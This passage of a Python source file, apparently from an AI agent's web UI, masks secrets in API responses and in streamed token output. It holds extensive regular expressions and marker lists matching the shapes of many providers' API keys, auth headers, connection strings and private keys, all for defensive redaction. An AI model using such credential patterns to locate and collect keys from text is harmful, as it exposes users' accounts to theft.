        r"|SG\.[A-Za-z0-9_-]{10,}"        # SendGrid API key
        r"|hf_[A-Za-z0-9]{10,}"           # HuggingFace token
        r"|r8_[A-Za-z0-9]{10,}"           # Replicate API token
        r"|npm_[A-Za-z0-9]{10,}"          # npm access token
        r"|pypi-[A-Za-z0-9_-]{10,}"       # PyPI API token
        r"|dop_v1_[A-Za-z0-9]{10,}"       # DigitalOcean PAT
        r"|doo_v1_[A-Za-z0-9]{10,}"       # DigitalOcean OAuth
        r"|am_[A-Za-z0-9_-]{10,}"         # AgentMail API key
        r"|sk_[A-Za-z0-9_]{10,}"          # ElevenLabs TTS key
        r"|tvly-[A-Za-z0-9]{10,}"         # Tavily search API key
        r"|exa_[A-Za-z0-9]{10,}"          # Exa search API key
        r"|gsk_[A-Za-z0-9]{10,}"          # Groq Cloud API key
        r"|syt_[A-Za-z0-9]{10,}"          # Matrix access token
        r"|retaindb_[A-Za-z0-9]{10,}"     # RetainDB API key
        r"|hsk-[A-Za-z0-9]{10,}"          # Hindsight API key
        r"|mem0_[A-Za-z0-9]{10,}"         # Mem0 Platform API key
        r"|brv_[A-Za-z0-9]{10,}"          # ByteRover API key
        r")(?![A-Za-z0-9_-])"
    )
    _AUTH_HDR_RE = _re.compile(
        r"""(Authorization:\s*(?:Bearer|Bot)\s+)([^\s'",\]\)]+)""",
        _re.IGNORECASE,
    )
    # A rejected image data URI can place a syntactically valid AWS key at an
    # arbitrary base64 alignment, immediately after another base64 character.
    # The general credential regex uses token boundaries to avoid rewriting
    # prose identifiers; this defense-in-depth pass ensures the fail-closed
    # image path still removes the maintainer's embedded-suffix attack even
    # when hermes-agent is unavailable and the local fallback owns redaction.
    _EMBEDDED_AWS_ACCESS_KEY_RE = _re.compile(r"AKIA[A-Z0-9]{16}")
    _ENV_RE = _re.compile(
        r"([A-Z0-9_]{0,50}(?:API_?KEY|TOKEN|SECRET|PASSWORD|PASSWD|CREDENTIAL|AUTH)[A-Z0-9_]{0,50})"
        r"\s*=\s*(['\"]?)(\S+)\2"
    )

    def _mask(token: str) -> str:
        return f"{token[:6]}...{token[-4:]}" if len(token) >= 18 else "***"

    def _env_replacement(match) -> str:
        key, quote, value = match.group(1), match.group(2), match.group(3)
        if not any(ch.isalnum() for ch in value):
            return match.group(0)
        return f"{key}={quote}{_mask(value)}{quote}"

    _CODE_ENV_KEY_LITERAL_RE = _re.compile(
        r"([A-Z0-9_]{0,50}(?:API_?KEY|TOKEN|SECRET|PASSWORD|PASSWD|CREDENTIAL|AUTH)[A-Z0-9_]{0,50}=)([\"'][)\]:,]+|[)\]:,]+)"
    )
    _ENV_KEY_PREFIX_RE = _re.compile(
        r"([A-Z0-9_]{0,50}(?:API_?KEY|TOKEN|SECRET|PASSWORD|PASSWD|CREDENTIAL|AUTH)[A-Z0-9_]{0,50}=)"
    )
    _REDACTED_ENV_VALUE_RE = _re.compile(
        r"(?:\*{3,}|[A-Za-z0-9][A-Za-z0-9_.:/+-]{0,32}\.\.\.[A-Za-z0-9_.:/+-]{1,16})"
    )

    def _restore_code_env_key_literals(original: str, redacted: str) -> str:
        if not isinstance(original, str) or not isinstance(redacted, str):
            return redacted
        # Both assignment-prefix patterns require '=' in the original text.
        if "=" not in original:
            return redacted
        literal_occurrences: dict[tuple[str, int], str] = {}
        original_counts: dict[str, int] = {}
        for match in _ENV_KEY_PREFIX_RE.finditer(original):
            key_prefix = match.group(1)
            occurrence = original_counts.get(key_prefix, 0)
            original_counts[key_prefix] = occurrence + 1
            literal_match = _CODE_ENV_KEY_LITERAL_RE.match(original, match.start())
            if literal_match:
                literal_occurrences[(key_prefix, occurrence)] = literal_match.group(2)
        if not literal_occurrences:
            return redacted
        redacted_counts: dict[str, int] = {}
        pieces = []
        last = 0
        for match in _ENV_KEY_PREFIX_RE.finditer(redacted):
            key_prefix = match.group(1)
            occurrence = redacted_counts.get(key_prefix, 0)
            redacted_counts[key_prefix] = occurrence + 1
            literal_suffix = literal_occurrences.get((key_prefix, occurrence))
            if literal_suffix is None:
                continue
            value_match = _REDACTED_ENV_VALUE_RE.match(redacted, match.end())
            if not value_match:
                continue
            pieces.append(redacted[last:value_match.start()])
            pieces.append(literal_suffix)
            last = value_match.end()
        if not pieces:
            return redacted
        pieces.append(redacted[last:])
        return "".join(pieces)

    def _fallback_redact(text: str) -> str:
        if not isinstance(text, str) or not text:
            return text
        text = _CRED_RE.sub(lambda m: _mask(m.group(1)), text)
        text = _EMBEDDED_AWS_ACCESS_KEY_RE.sub(lambda m: _mask(m.group(0)), text)
        text = _AUTH_HDR_RE.sub(lambda m: m.group(1) + _mask(m.group(2)), text)
        # Earlier passes may remove delimiters; test the text actually scanned.
        if "=" in text:
            text = _ENV_RE.sub(_env_replacement, text)
        text = _redact_private_key_blocks(text)
        return text

    try:
        from agent.redact import redact_sensitive_text
    except ImportError:
        return _fallback_redact

    _policy_ns = _redaction_policy_namespace(
        redact_sensitive_text, sys.modules.get("agent.redact")
    )

    def _combined_redact(text: str) -> str:
        if not isinstance(text, str) or not text:
            return text
        # WebUI API responses are a hard safety boundary — pass force=True so the
        # agent's broader patterns (Stripe sk_live_, Google AIza…, JWT eyJ…, DB
        # connection strings, Telegram bot tokens) run regardless of the user's
        # HERMES_REDACT_SECRETS opt-in. The local fallback then handles the
        # common short-prefix shapes the agent omits (ghp_, sk-, hf_, AKIA).
        try:
            agent_redacted = redact_sensitive_text(text, force=True)
        except TypeError:
            # Older hermes-agent builds that predate the force kwarg.
            agent_redacted = redact_sensitive_text(text)
        agent_redacted = _restore_code_env_key_literals(text, agent_redacted)
        return _fallback_redact(agent_redacted)

    _combined_redact._redaction_policy_ns = _policy_ns
    return _combined_redact


_redact_fn_uncached = _build_redact_fn()

# Repeated dashboard polls re-request the same unchanged session payloads, so
# the combined redactor (~15 regex passes per string) was the dominant CPU cost
# under concurrent polling — enough to wedge the single-process server behind
# the GIL and surface as "Mất kết nối" in the browser. For a FIXED agent policy
# the redactor is pure and deterministic (force=True, fixed masking), so
# identical strings map to identical output. The policy itself can grow at
# runtime (see _REDACTION_POLICY_KEYS), so the memo is scoped to the policy
# fingerprint by ``_redact_fn_cached`` below (#8844).
_REDACT_CACHE_MAXSIZE = 4096
_redact_fn_lru = functools.lru_cache(maxsize=_REDACT_CACHE_MAXSIZE)(_redact_fn_uncached)

# Cap per-entry size so a handful of giant tool-output dumps can't evict the
# thousands of small recurring strings that actually benefit, or balloon RSS.
_REDACT_CACHE_MAX_TEXT_LEN = 16384

# Strings above that threshold deliberately stay UNCACHED and re-run the full
# redactor on every request, even though they dominate the recurring cost of a
# large session (measured: 59 large strings, 29 unique, 1.68s per request on a
# real 22MB session). Memoizing them by input text alone is not safe:
# ``agent.redact.register_redaction_patterns()`` lets a plugin extend the
# secret matcher at runtime, and the installed registry exposes neither a
# policy generation the cache key could include nor a hook that could clear
# it. A large blob primed before such a registration would keep being served
# with the newly-registered secret intact through session, SSE and
# public-share projections. Until the agent registry exposes a generation,
# large strings fail closed.
#
# tests/test_redact_large_string_cache.py pins this against the real agent
# registry: prime a large string, register a pattern, the next response must
# be redacted.


def _redaction_policy_namespace_of(lru):
    """Policy namespace of the redactor *lru* memoizes (empty when unknown)."""
    ns = getattr(getattr(lru, "__wrapped__", None), "_redaction_policy_ns", None)
    return ns if isinstance(ns, (dict, MappingProxyType)) else _NO_REDACTION_POLICY


def _redaction_policy_state_for(lru):
    """``(lru, policy_ns.get, _PREFIX_RE, _PREFIX_SUBSTRINGS, has_plugin_patterns)`` as seen now.

    The state holds strong references to the fingerprint objects, so their
    identities cannot be recycled while they are compared with ``is``.

    ``has_plugin_patterns`` (#8847) is recomputed only when the fingerprint
    moves, so it needs no invalidation of its own. It is read AFTER the
    fingerprint: every registry shape (a list, later a per-source dict) is
    mutated before ``_rebuild_prefix_matcher()`` rebinds the fingerprint, so a
    state holding the new fingerprint has seen the new registry. If the
    registry name is absent but plugins can still register patterns (the
    Agent renamed its private registry), WebUI can't tell, so it reports True
    and fails closed. Without either name (an Agent that predates the
    registry, or no policy namespace) it reports False: today's prefilter.
    """
    get = _redaction_policy_namespace_of(lru).get
    prefix_re, prefix_substrings = get("_PREFIX_RE"), get("_PREFIX_SUBSTRINGS")
    registry = get("_PLUGIN_PREFIX_PATTERNS", _REDACTION_POLICY_MISSING)
    if registry is not _REDACTION_POLICY_MISSING:
        has_plugin_patterns = bool(registry)
    else:  # the registry can't be read: fail closed if plugins can register
        register = get("register_redaction_patterns", _REDACTION_POLICY_MISSING)
        has_plugin_patterns = register is not _REDACTION_POLICY_MISSING
    return (lru, get, prefix_re, prefix_substrings, has_plugin_patterns)


_redaction_policy_lock = threading.Lock()
_redaction_policy_state = _redaction_policy_state_for(_redact_fn_lru)


def _sync_redaction_policy():
    """Slow path: the memo or the agent policy changed since the last call.

    A policy change ROTATES to a fresh LRU instead of clearing in place. A
    request already computing under the old policy then finishes into the
    retired cache, which nothing consults again, so it cannot repopulate the
    live memo with a pre-registration result after the switch. A memo rebound
    by someone else (tests patch ``_redact_fn_lru``, then restore it) is
    adopted and cleared, since its entries may predate the current policy.
    """
    global _redact_fn_lru, _redaction_policy_state
    with _redaction_policy_lock:
        lru = _redact_fn_lru
        state = _redaction_policy_state
        current = _redaction_policy_state_for(lru)
        if lru is state[0]:
            if current[2] is state[2] and current[3] is state[3]:
                return state  # another thread already synced this policy
            try:
                maxsize = lru.cache_info().maxsize
            except Exception:
                maxsize = _REDACT_CACHE_MAXSIZE
            retired = lru
            lru = functools.lru_cache(maxsize=maxsize)(lru.__wrapped__)
            current = (lru,) + current[1:]
            # Publish the new cache before the state that vouches for it.
            _redact_fn_lru = lru
            clear = getattr(retired, "cache_clear", None)
        else:
            clear = getattr(lru, "cache_clear", None)
        if callable(clear):
            clear()
        _redaction_policy_state = current
        return current


def _current_redaction_policy():
    """The policy state for the memo and Agent policy in force now (#8844)."""
    lru = _redact_fn_lru
    state = _redaction_policy_state
    policy_get = state[1]
    if lru is state[0] and policy_get("_PREFIX_RE") is state[2] and policy_get("_PREFIX_SUBSTRINGS") is state[3]:
        return state
    return _sync_redaction_policy()


def _redact_fn_cached(text):
    if len(text) > _REDACT_CACHE_MAX_TEXT_LEN:
        return _redact_fn_uncached(text)
    return _current_redaction_policy()[0](text)


_SENSITIVE_CASE_MARKERS = (
    "sk-",
    "ghp_",
    "github_pat_",
    "gho_",
    "ghu_",
    "ghs_",
    "ghr_",
    "AKIA",
    "xoxb-",
    "xoxa-",
    "xoxp-",
    "xoxr-",
    "xoxs-",
    "AIza",
    "pplx-",
    "fal_",
    "fc-",
    "bb_live_",
    "gAAAA",
    "sk_live_",
    "sk_test_",
    "rk_live_",
    "SG.",
    "hf_",
    "r8_",
    "npm_",
    "pypi-",
    "dop_v1_",
    "doo_v1_",
    "am_",
    "sk_",
    "tvly-",
    "exa_",
    "gsk_",
    "syt_",
    "retaindb_",
    "hsk-",
    "mem0_",
    "brv_",
    "eyJ",
    "-----BEGIN",
)
_SENSITIVE_LOWER_MARKERS = (
    "authorization: bearer ",
    "authorization: bot ",
    "private key",
    "postgres://",
    "postgresql://",
    "mysql://",
    "mongodb://",
    "redis://",
    "amqp://",
    "://",  # stage-348 Opus SHOULD-FIX: catch http(s)/ws(s)/ftp URL userinfo + sensitive query params (#2171 follow-up)
    "access_token",
    "refresh_token",
    "id_token",
    "api_key",
    "apikey",
    "client_secret",
    "auth_token",
    "raw_secret",
    "secret_input",
    "key_material",
    "x-amz-signature",
    "token=",
    "secret=",
    "password=",
    "authorization=",
    "key=",
    '"token"',
    '"secret"',
    '"password"',
    '"bearer"',
)
# ``(?<!\d)`` starts the digit run only at its first digit. Without it a
# search retried the run from every digit, each try scanning to the run's end
# (quadratic in the run length). A match that starts inside a run also starts
# at its first digit, so the verdict and the leftmost match are unchanged.
_SENSITIVE_TELEGRAM_MARKER_RE = _re.compile(r"(?:bot)?(?<!\d)\d{8,}:[-A-Za-z0-9_]{30,}")
_SENSITIVE_DISCORD_MARKER_RE = _re.compile(r"<@!?\d{17,20}>")
_SENSITIVE_PHONE_MARKER_RE = _re.compile(r"(?<![A-Za-z0-9])\+[1-9]\d{6,14}(?![A-Za-z0-9])")
# Env/assignment key names start the secret at the NAME, not at the "=" the
# value regexes anchor on — and the env key-name pattern only recognises a
# complete keyword. When a delta boundary falls inside one ("OPENAI_API" |
# "_KEY=…"), neither half carries a matchable shape, so the value that
# follows streams raw. These are the keyword literals that pattern's
# alternation reduces to; the prefilter below and the stream tail window both
# need them: PASSWD / CREDENTIAL / AUTH are masked by the env regex but are
# absent from the fixed marker table, so without this the prefilter would
# short-circuit and return the value verbatim.
_STREAM_ENV_KEYWORDS = (
    "api_key",
    "apikey",
    "token",
    "secret",
    # Lower-case: both consumers compare against ``text.lower()``
    # (_might_contain_sensitive_text and _stream_env_key_prefix_tail);
    # an upper-case literal matched nothing there and let PASSWORDS=… stream
    # raw (including at flush, where the redactor runs _redact_text).
    "password",
    "passwd",
    "credential",
    "auth",
)


# The prefilter runs on every string of every API response — ~74k strings /
# ~19MB on a real large session — and cProfile showed it costing 2.98s of the
# 3.7s redaction pass once the redactor's own caches are warm. The work is
# pure and deterministic (fixed marker tuples, fixed patterns), so identical
# text always yields the same verdict and is safe to memoize without
# invalidation, exactly like `_redact_fn_cached` above.
#
# Note on what was NOT done: replacing the 71 `in` scans with one compiled
# alternation looks like the obvious fix, but measured 38% SLOWER on the real
# payload (2.60s vs 1.88s). CPython's substring search is already a tuned
# C-level algorithm, and a large regex alternation has to try each branch at
# each position. Memoizing the verdict avoids the scan entirely instead.
#
# Bounds: the cache retains the raw text as its key, so what matters for RSS
# is the object's byte size, not its character count -- a 16k-character
# string of 4-byte code points is ~64 KiB, and 8192 of them would pin ~512 MiB
# for the process lifetime. Each entry is therefore gated on
# ``sys.getsizeof(text)`` (O(1), counts the actual allocation, width-aware),
# and the entry count is capped, which gives a hard ceiling on retained key
# bytes of _SENSITIVE_PREFILTER_CACHE_SIZE * _SENSITIVE_PREFILTER_MAX_ENTRY_BYTES
# (16 MiB) plus lru_cache's fixed per-entry link overhead. Values are the two
# bool singletons and cost nothing. Strings above the byte gate -- clean or
# sensitive -- simply run the scan uncached and are never retained.
_SENSITIVE_PREFILTER_CACHE_SIZE = 8192
_SENSITIVE_PREFILTER_MAX_ENTRY_BYTES = 2048
_SENSITIVE_PREFILTER_MAX_RETAINED_KEY_BYTES = (
    _SENSITIVE_PREFILTER_CACHE_SIZE * _SENSITIVE_PREFILTER_MAX_ENTRY_BYTES
)


def _might_contain_sensitive_text_uncached(text: str) -> bool:
    """Cheap prefilter before the full agent+fallback redaction pass."""
    if not isinstance(text, str) or not text:
        return False
    if any(marker in text for marker in _SENSITIVE_CASE_MARKERS):
        return True
    lower = text.lower()
    if any(marker in lower for marker in _SENSITIVE_LOWER_MARKERS):
        return True
    if ":" in text and _SENSITIVE_TELEGRAM_MARKER_RE.search(text):
        return True
    if "<@" in text and _SENSITIVE_DISCORD_MARKER_RE.search(text):
        return True
    if "+" in text and _SENSITIVE_PHONE_MARKER_RE.search(text):
        return True
    # The env regex masks values behind PASSWD / CREDENTIAL / AUTH too, but
    # none of those words is in the fixed marker table above: without this the
    # prefilter short-circuits and _redact_text returns the assignment
    # verbatim, so the value behind an env key — complete or split across
    # deltas — would never be masked.
    if "=" in text and any(keyword in lower for keyword in _STREAM_ENV_KEYWORDS):
        return True
    return False


_might_contain_sensitive_text_lru = functools.lru_cache(
    maxsize=_SENSITIVE_PREFILTER_CACHE_SIZE
)(_might_contain_sensitive_text_uncached)


def _might_contain_sensitive_text(text: str) -> bool:
    """Memoized wrapper around the prefilter.

    Falls back to the uncached scan for non-strings and for any string whose
    object size exceeds the per-entry byte gate, so the cache can never be
    poisoned by an unhashable value and its retained bytes stay hard-bounded.
    """
    if not isinstance(text, str) or not text:
        return False
    if sys.getsizeof(text) > _SENSITIVE_PREFILTER_MAX_ENTRY_BYTES:
        return _might_contain_sensitive_text_uncached(text)
    return _might_contain_sensitive_text_lru(text)


def _redact_text(text: str, *, _enabled: bool | None = None) -> str:
    """Redact sensitive text from API responses. Respects api_redact_enabled setting.

    The ``_enabled`` parameter is an internal optimization for callers that
    redact many strings in a single response — `redact_session_data()` reads
    the setting once and threads it through ``_redact_value`` so we avoid
    re-loading settings.json from disk per string. (Opus pre-release perf fix.)
    """
    if not isinstance(text, str) or not text:
        return text
    if _enabled is None:
        from api.config import load_settings
        _enabled = bool(load_settings().get("api_redact_enabled", True))
    if not _enabled:
        return text
    # The prefilter knows only WebUI's fixed markers, not the token shapes a
    # plugin registered with the Agent at runtime. While any exist, every
    # string goes to the Agent (fail closed, #8847); without them the shortcut
    # and its cost are unchanged.
    if not _might_contain_sensitive_text(text) and not _current_redaction_policy()[4]:
        return text
    return _redact_fn_cached(text)


# ── #8901: redaction for live & replayed SSE token deltas ──────────────────
# put('token', {'text': text}) (api/streaming.py) and the gateway delta
# sites (api/gateway_chat.py) bypassed _redact_text entirely: only the done
# and error payloads were redacted, so a secret of any shape (built-in or
# plugin-registered) streamed mid-turn reached the browser raw, and a journal
# replay after reconnect re-sent the same raw delta.
#
# Per-delta redaction is not enough. A provider can split a secret across
# consecutive deltas ("sk-" + "abc…"), so no single delta carries a
# redactable token — and redacting each delta alone would emit "sk-" before
# the rest arrives, leaving the browser holding the secret's prefix.
#
# StreamDeltaRedactor therefore keeps a raw tail window per stream and only
# releases text once no secret pattern can still span the cut: the longest
# trailing run that could still grow into a marker (down to the marker's
# first character) is held back, and every position where a redactable
# secret could start pins the cut at or before itself — until its mask
# proves the secret complete (however long it runs) or its window proves a
# false positive. Released chunks still go through _redact_text, so all
# masking rules stay in one place; because the redacted text is what enters
# the run journal, a replay is safe by construction.

# Longest secret a pattern can match in practice: covers API keys, JWT-ish
# tokens and connection strings. PEM private-key blocks get a larger window
# because they run to kilobytes.
_STREAM_DELTA_WINDOW = 1024
_STREAM_DELTA_PEM_WINDOW = 16384
# How much of the ALREADY-EMITTED text to keep for the cross-frame check.
# The longest literal marker is 22 characters ("authorization: bearer "), so
# any marker split across a frame edge has its head inside this window.
_STREAM_EMITTED_TAIL_LEN = 64
# Replacement for a segment whose own mask comes up empty but whose head left
# in an earlier frame. The joined text is a secret, this segment is its body:
# there is no safe partial to show, so the whole segment is masked.
_STREAM_SPLIT_SECRET_TEXT = "***"
# A mask product sitting exactly at the buffer end means the secret it masks
# is still growing. The local fallback (no Agent installed) keeps six leading
# and four trailing characters visible — ``abcdef...wxyz`` — so the mask ends
# in the segment's own tail. The Agent's masks end in ``***``/a bracketed tag,
# which the tail-difference check below already handles.
_MASK_PRODUCT_AT_END_RE = _re.compile(r"(?:\*\*\*|\S{6}\.\.\.\S{4})$")
# KEY=value shapes (env/API assignments): the key name is where the secret
# starts, well before the "=" that the value regexes anchor on.
_STREAM_ENV_KEY_NAME_RE = _re.compile(
    r"[A-Z0-9_]{0,50}(?:API_?KEY|TOKEN|SECRET|PASSWORD|PASSWD|CREDENTIAL|AUTH)[A-Z0-9_]{0,50}"
)
# The literal markers whose PREFIX can arrive before the rest of the marker.
# Only these need the tail window: a pattern-shaped secret (the regexes above)
# is recognised by its whole shape, so a partial arrival is not yet a secret
# and must not be held back — holding it would split ordinary text.
_STREAM_MARKER_PREFIXES = tuple(
    marker for marker in (
        _SENSITIVE_CASE_MARKERS + _SENSITIVE_LOWER_MARKERS
    ) if isinstance(marker, str) and marker
)
# The env pattern's key-name arms are ``[A-Z0-9_]{0,50}`` on both sides of the
# keyword, so only a trailing upper-case run can be part of a matchable name.
_STREAM_ENV_NAME_RUN_RE = _re.compile(r"[A-Z0-9_]{1,50}$")
# Marker prefixes whose one-shot redaction does NOT require a token boundary:
# ``_EMBEDDED_AWS_ACCESS_KEY_RE`` and ``_AUTH_HDR_RE`` match mid-word, so a
# secret of that family can legally start mid-word and a provider may split it
# there. The tail window must therefore hold such a prefix even when
# ``_prefix_starts_at_word_boundary`` fails — otherwise a word ending in
# "AK" followed by the key's body releases the marker head before the
# cross-frame check ever sees a complete shape. All other markers are
# boundary-anchored in the one-shot pass, so holding them mid-word would
# split ordinary prose ("do" | "g").
_STREAM_NO_BOUNDARY_MARKER_PREFIXES = frozenset((
    "akia",
    "authorization: bearer ",
    "authorization: bot ",
))


def _matching_paren(pattern: str, start: int) -> int:
    """Index of the ``)`` closing the ``(`` at *start*, or -1 when unbalanced."""
    depth = 0
    in_class = False
    escaped = False
    for i in range(start, len(pattern)):
        ch = pattern[i]
        if escaped:
            escaped = False
            continue
        if ch == "\\":
            escaped = True
            continue
        if in_class:
            if ch == "]":
                in_class = False
            continue
        if ch == "[":
            in_class = True
        elif ch == "(":
            depth += 1
        elif ch == ")":
            depth -= 1
            if depth == 0:
                return i
    return -1


def _literal_prefix_of(part: str) -> str:
    """Leading literal run of one top-level alternative branch.

    Stops at the first regex structure that consumes characters in an
    unpredictable way (character class, quantifier, group, anchor). Escaped
    punctuation is literal; lookarounds and flag-only groups consume nothing
    and are skipped so their following literals still count.
    """
    chars: list[str] = []
    i = 0
    n = len(part)
    while i < n:
        ch = part[i]
        if ch == "\\":
            nxt = part[i + 1] if i + 1 < n else ""
            if nxt and not nxt.isalnum() and nxt != "_":
                chars.append(nxt)
                i += 2
                continue
            break  # \d \w \s \b …: character class / assertion, not a literal
        if ch == "(":
            close = _matching_paren(part, i)
            if close == -1:
                break
            inner = part[i + 1 : close]
            if inner.startswith(("?=", "?!", "?<=", "?<!")) or _re.fullmatch(
                r"\?[aiLmsux-]+", inner
            ):
                i = close + 1
                continue
            break
        if ch in "[]{}()*+?^$|.":
            break
        chars.append(ch)
        i += 1
    return "".join(chars)


def _split_top_level_alternation(pattern: str) -> list[str]:
    """Split *pattern* on ``|`` characters outside any ``(...)`` group."""
    parts: list[str] = []
    current: list[str] = []
    depth = 0
    in_class = False
    i = 0
    n = len(pattern)
    while i < n:
        ch = pattern[i]
        if ch == "\\":
            if i + 1 < n:
                current.append(pattern[i : i + 2])
                i += 1  # the escaped character is consumed with its backslash
            i += 1
            continue
        if in_class:
            current.append(ch)
            if ch == "]":
                in_class = False
            i += 1
            continue
        if ch == "[":
            in_class = True
            current.append(ch)
            i += 1
            continue
        if ch == "(":
            depth += 1
            current.append(ch)
            i += 1
            continue
        if ch == ")":
            depth = max(0, depth - 1)
            current.append(ch)
            i += 1
            continue
        if ch == "|" and depth == 0:
            parts.append("".join(current))
            current = []
            i += 1
            continue
        current.append(ch)
        i += 1
    parts.append("".join(current))
    return parts


@functools.lru_cache(maxsize=256)
def _regex_literal_prefixes(pattern: str) -> tuple[str, ...]:
    """Literal strings every match of *pattern* must start with.

    The Agent policy's ``_PREFIX_RE`` may hold patterns whose ``_PREFIX_SUBSTRINGS``
    pre-screen is empty; ``_stream_secret_starts`` can then only record a
    *complete* match, so a secret split across deltas loses its start before
    the head ever matches. Extracting each alternative's leading literal lets
    the stream scan pin the cut from the first partial frame. A branch with no
    extractable literal is skipped (the caller keeps today's complete-match-only
    behaviour for it).

    The real Agent matcher wraps every accepted plugin prefix in a
    non-capturing group (``(?:a|b|…)``), and registration requires at least two
    leading literal characters. Those group bodies are therefore candidates
    too, not just the top level.
    """
    if not isinstance(pattern, str) or not pattern:
        return ()
    candidates = _split_top_level_alternation(pattern)
    i = 0
    in_class = False
    while i < len(pattern):
        ch = pattern[i]
        if ch == "\\":
            i += 2
            continue
        if in_class:
            if ch == "]":
                in_class = False
            i += 1
            continue
        if ch == "[":
            in_class = True
            i += 1
            continue
        if not pattern.startswith("(?:", i):
            i += 1
            continue
        close = _matching_paren(pattern, i)
        if close == -1:
            break
        candidates.extend(
            _split_top_level_alternation(pattern[i + 3 : close])
        )
        i = close + 1
    # A 1-character literal (a ``\.`` branch extracts just ".") would pin every
    # ordinary sentence's period at every feed — the scan must be as tolerant as
    # the existing _PREFIX_SUBSTRINGS pre-screen (shortest entries: "SG", "AQ")
    # but never a bare punctuation mark.
    prefixes = tuple(
        dict.fromkeys(
            prefix
            for part in candidates
            if (prefix := _literal_prefix_of(part))
            and len(prefix) >= 2
            and any(ch.isalnum() or ch == "_" for ch in prefix)
        )
    )
    return prefixes


@functools.lru_cache(maxsize=256)
def _regex_literal_prefix_index(pattern: str, ignorecase: bool) -> tuple[int, frozenset[str]]:
    """``(max_prefix_len, all_proper_prefixes)`` for the streaming tail scan."""
    literals = _regex_literal_prefixes(pattern)
    if ignorecase:
        literals = tuple(literal.lower() for literal in literals)
    prefixes = frozenset(
        literal[:size]
        for literal in literals
        for size in range(1, len(literal))
    )
    return max((len(literal) for literal in literals), default=0), prefixes


def _stream_secret_starts(text: str) -> tuple[list[int], set[int], bool]:
    """Positions in *text* where a redactable secret could start.

    A conservative superset of the real secret starts: a false positive only
    delays output (the cut is pinned), while a false negative would leak a
    split secret — so the scan errs toward holding text back. Sources:
    WebUI's fixed markers (the same ones _might_contain_sensitive_text
    uses), the env KEY=value key-name shape, the PEM private-key header, and
    the agent policy's _PREFIX_RE / _PREFIX_SUBSTRINGS, which include any
    pattern a plugin registered at runtime.

    Returns ``(starts, pem_starts, policy_complete)``; *pem_starts* is the
    subset opening a multi-kilobyte PEM block, which pins the cut for longer.
    When the policy cannot be read or applied, *policy_complete* is False and
    the caller must hold the buffer rather than assume no plugin secret starts.
    """
    starts: list[int] = []
    pem: set[int] = set()
    lower = text.lower()
    for marker in _SENSITIVE_CASE_MARKERS:
        idx = text.find(marker)
        while idx != -1:
            starts.append(idx)
            idx = text.find(marker, idx + 1)
    for marker in _SENSITIVE_LOWER_MARKERS:
        idx = lower.find(marker)
        while idx != -1:
            starts.append(idx)
            idx = lower.find(marker, idx + 1)
    for pattern in (
        _SENSITIVE_TELEGRAM_MARKER_RE,
        _SENSITIVE_DISCORD_MARKER_RE,
        _SENSITIVE_PHONE_MARKER_RE,
        _STREAM_ENV_KEY_NAME_RE,
    ):
        starts.extend(m.start() for m in pattern.finditer(text))
    idx = lower.find("-----begin")
    while idx != -1:
        starts.append(idx)
        pem.add(idx)
        idx = lower.find("-----begin", idx + 1)
    try:
        policy = _current_redaction_policy()
        prefix_re = policy[2]
        if prefix_re is not None:
            starts.extend(m.start() for m in prefix_re.finditer(text))
            # Complete matches are not enough: a plugin pattern with an empty
            # _PREFIX_SUBSTRINGS pre-screen leaves a split secret's start
            # unrecorded until the WHOLE token arrives, and the released head
            # then falls out of the emitted window (Greptile P1 #9226). Scan
            # the pattern's leading literals so a partial frame still pins.
            if prefix_re.flags & _re.IGNORECASE:
                needle = lower
                fold_literal = True
            else:
                needle = text
                fold_literal = False
            for literal in _regex_literal_prefixes(getattr(prefix_re, "pattern", "")):
                candidate = literal.lower() if fold_literal else literal
                idx = needle.find(candidate)
                while idx != -1:
                    starts.append(idx)
                    idx = needle.find(candidate, idx + 1)
        for substring in policy[3] or ():
            if not isinstance(substring, str):
                return starts, pem, False
            if not substring:
                continue
            idx = text.find(substring)
            while idx != -1:
                starts.append(idx)
                idx = text.find(substring, idx + 1)
    except Exception:
        # Plugin prefixes are the only starts for runtime-registered secrets.
        # If any part of that policy is unavailable, releasing text would be a
        # fail-open leak; the next healthy feed can still redact the held buffer.
        return starts, pem, False
    return starts, pem, True


_STREAM_POLICY_UNAVAILABLE_TEXT = "[REDACTED: policy unavailable]"


def _redact_stream_tail(text: str) -> str:
    """Redact a terminal tail, replacing it when safety cannot be established."""
    if not text:
        return text
    try:
        return _redact_text(text, _enabled=True)
    except Exception:
        return _STREAM_POLICY_UNAVAILABLE_TEXT


class StreamDeltaRedactor:
    """Redact secrets across streamed SSE token deltas (#8901).

    One instance per stream, created where the SSE worker is set up, driven
    by the token callbacks and flushed when the stream settles. Not
    thread-safe by design: the streaming contract has a single writer per
    stream, the same one that owns STREAM_PARTIAL_TEXT.
    """

    def __init__(self):
        from api.config import load_settings
        self._enabled = bool(load_settings().get("api_redact_enabled", True))
        self._tail = ""
        # Already-emitted text, kept so the next segment can be checked for a
        # secret whose head crossed the frame edge (see _close_cross_frame_secret).
        self._emitted_tail = ""

    @property
    def enabled(self) -> bool:
        """The effective api_redact_enabled snapshot taken at stream start."""
        return self._enabled

    def _stream_env_key_prefix_tail(self, text: str) -> str:
        """Hold a trailing upper-case key-name run ending in a partial keyword.

        The env key-name pattern only recognises a *complete* keyword, so a
        delta boundary that falls inside one leaves neither half matchable
        (``"OPENAI_API"`` | ``"_KEY=…"``, ``"DB_PASS"`` | ``"WORD=…"``) and the
        value that follows streams raw. When the trailing ``[A-Z0-9_]`` run
        ends in a keyword's proper prefix, hold the WHOLE run: the next delta
        completes the name, the pattern matches from the run's start, and the
        value stays pinned behind it.
        """
        run = _STREAM_ENV_NAME_RUN_RE.search(text)
        if run is None:
            return ""
        lower_run = run.group(0).lower()
        # No token-boundary check here (unlike the literal marker prefixes):
        # the one-shot env pattern has no left anchor, so "<lowercase>DB_PASSWORD=…"
        # is masked by _redact_text too. A boundary-only hold released the
        # partial name, and whitespace before "=" could then push the name
        # out of the bounded emitted history before the cross-frame check
        # saw it.
        for keyword in _STREAM_ENV_KEYWORDS:
            upper = len(keyword) - 1
            for size in range(min(upper, len(lower_run)), 0, -1):
                if keyword.startswith(lower_run[-size:]):
                    return text[run.start():]
        return ""

    def _stream_policy_prefix_tail(self, text: str) -> str:
        """Hold a trailing partial literal from the runtime policy regex.

        The Agent policy wraps each accepted prefix in a non-capturing group.
        Scanning only complete extracted literals still leaks a split inside
        the literal itself, so hold its proper prefixes as well. The policy
        matcher is left-boundary anchored, just like ``_CRED_RE``; requiring
        the same boundary here keeps ordinary prose whole.
        """
        try:
            policy = _current_redaction_policy()
            prefix_re = policy[2]
            if prefix_re is None:
                return ""
